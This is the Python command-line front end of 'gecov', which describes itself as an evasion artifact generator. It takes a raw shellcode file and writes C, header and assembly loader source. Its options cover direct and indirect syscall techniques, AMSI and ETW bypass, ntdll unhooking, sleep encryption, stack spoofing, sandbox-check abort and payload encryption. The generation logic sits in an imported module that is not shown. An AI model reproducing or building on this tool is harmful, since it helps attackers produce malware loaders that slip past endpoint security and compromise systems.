#!/usr/bin/env python3
import argparse
import sys
import os

VERSION = "1.1.0"

BANNER = r"""

_______ ____________________   __
__  __ `/  _ \  ___/  __ \_ | / /
_  /_/ //  __/ /__ / /_/ /_ |/ /
_\__, / \___/\___/ \____/_____/
/____/
"""

def banner():
    lines = BANNER.strip("\n").splitlines()
    width = max(len(l) for l in lines)
    print("\n".join(lines))
    print(f"{' ' * (width - len(f'v{VERSION}'))}v{VERSION}")
    print()

SSN_METHODS = ["static", "freshycalls", "hells-gate", "halos-gate", "tartarus", "from-disk", "recycled", "hw-breakpoint"]
INVOCATION_METHODS = ["embedded", "indirect", "randomized", "egg", "callstack"]
EVASION_TECHNIQUES = ["amsi-bypass", "etw-bypass", "unhook-ntdll", "anti-debug", "sleep-encrypt", "stack-spoof", "string-encrypt", "module-stomp", "hide-threads"]
ENCRYPTION_METHODS = ["aes", "xor", "rc4"]

def choices_for(opt):
    return {
        "--ssn": SSN_METHODS,
        "--invocation": INVOCATION_METHODS,
        "--evasion": EVASION_TECHNIQUES,
        "--encrypt": ENCRYPTION_METHODS,
    }.get(opt)

def option_help(opt):
    return {
        "--ssn": "SSN Resolution method",
        "--invocation": "Invocation method for syscalls",
        "--evasion": "Evasion techniques comma-separated",
        "--shellcode": "Path to raw shellcode .bin file",
        "--encrypt": "Encryption method",
        "--output": "Output base name without extension",
        "--out-dir": "Output directory for generated files",
        "--delay": "Sleep seconds before execution",
        "--sandbox-check": "Abort if sandbox detected",
        "--compile": "Compile generated .cs to .exe",
    }.get(opt)

def show_option_help(opt):
    vals = choices_for(opt)
    desc = option_help(opt)
    print(f"[INFO] {opt}: {desc}")
    if vals:
        print("[INFO] values:")
        for v in vals:
            print(f"       {v}")
    print()

def build_parser():
    p = argparse.ArgumentParser(
        prog="gecov",
        add_help=False,
        usage=argparse.SUPPRESS,
        description="Evasion artifact generator for operators",
    )
    p.add_argument("-h", "--help", action="help", help="Show help")
    p.add_argument("-V", "--version", action="version",
                   version=f"gecov {VERSION}", help="Show version")

    p.add_argument("--ssn", dest="ssn", default="recycled",
                   choices=SSN_METHODS, help="SSN Resolution method")
    p.add_argument("--invocation", dest="invocation", default="randomized",
                   choices=INVOCATION_METHODS, help="Invocation method")
    p.add_argument("--evasion", dest="evasion", default="",
                   help="Evasion techniques comma-separated")

    p.add_argument("--shellcode", dest="shellcode", required=True,
                   help="Path to raw shellcode .bin file")
    p.add_argument("--encrypt", dest="encrypt", default="aes",
                   choices=ENCRYPTION_METHODS, help="Encryption method")
    p.add_argument("--output", dest="output", required=True,
                   help="Output base name without extension")
    p.add_argument("--out-dir", dest="out_dir", default="out",
                   help="Output directory for generated files")
    p.add_argument("--delay", dest="delay", type=int, default=0,
                   help="Sleep seconds before execution")
    p.add_argument("--sandbox-check", dest="sandbox_check", action="store_true",
                   help="Abort if sandbox detected")
    p.add_argument("--compile", dest="compile", action="store_true",
                   help="Compile generated .cs to .exe")
    return p

def show_examples():
    print("examples:")
    print("  gecov --ssn recycled --invocation randomized --evasion amsi-bypass --shellcode payload.bin --output loader")
    print("  gecov --ssn recycled --invocation indirect --evasion amsi-bypass,etw-bypass --shellcode payload.bin --output loader --delay 5")
    print("  gecov --ssn recycled --invocation randomized --evasion amsi-bypass,etw-bypass,unhook-ntdll --shellcode payload.bin --output loader --compile")
    print()

def parse_evasion_list(evasion_str):
    if not evasion_str:
        return []
    return [t.strip() for t in evasion_str.split(",") if t.strip()]

def validate_evasion_techniques(techniques):
    invalid = [t for t in techniques if t not in EVASION_TECHNIQUES]
    if invalid:
        print(f"[ERROR] Unknown evasion techniques: {', '.join(invalid)}")
        sys.exit(1)

def generate_loader(args):
    try:
        from modules.builder import Builder
    except ImportError:
        print("[ERROR] Failed to import Builder")
        return False

    if not os.path.exists(args.shellcode):
        print(f"[ERROR] Shellcode file not found: {args.shellcode}")
        return False

    evasion_list = parse_evasion_list(args.evasion)
    validate_evasion_techniques(evasion_list)

    if not os.path.exists(args.out_dir):
        os.makedirs(args.out_dir)

    print(f"[INFO] SSN Method: {args.ssn}")
    print(f"[INFO] Invocation: {args.invocation}")
    print(f"[INFO] Evasion: {', '.join(evasion_list) if evasion_list else 'none'}")
    print(f"[INFO] Output Directory: {args.out_dir}")

    builder = Builder()

    builder.set_ssn(args.ssn)
    builder.set_invocation(args.invocation)

    for tech in evasion_list:
        builder.add_evasion(tech)

    header_code = builder.gen_header()
    source_code = builder.gen_source(args.output)
    asm_code = builder.gen_asm()

    header_file = os.path.join(args.out_dir, f"{args.output}.h")
    source_file = os.path.join(args.out_dir, f"{args.output}.c")
    asm_file = os.path.join(args.out_dir, f"{args.output}.asm")

    with open(header_file, "w") as f:
        f.write(header_code)
    print(f"[INFO] Generated {header_file}")

    with open(source_file, "w") as f:
        f.write(source_code)
    print(f"[INFO] Generated {source_file}")

    if asm_code:
        with open(asm_file, "w") as f:
            f.write(asm_code)
        print(f"[INFO] Generated {asm_file}")

    return True

def main():
    banner()

    for i, a in enumerate(sys.argv):
        if a in ("-h", "--help") and i > 0 and sys.argv[i - 1].startswith("-"):
            opt = sys.argv[i - 1]
            if opt not in ("-h", "--help", "-V", "--version"):
                show_option_help(opt)
                sys.exit(0)

    parser = build_parser()
    if "-h" in sys.argv or "--help" in sys.argv:
        parser.print_help()
        show_examples()
        sys.exit(0)

    args = parser.parse_args()

    if not generate_loader(args):
        sys.exit(1)

    print("[INFO] Loader generated successfully")

if __name__ == "__main__":
    main()
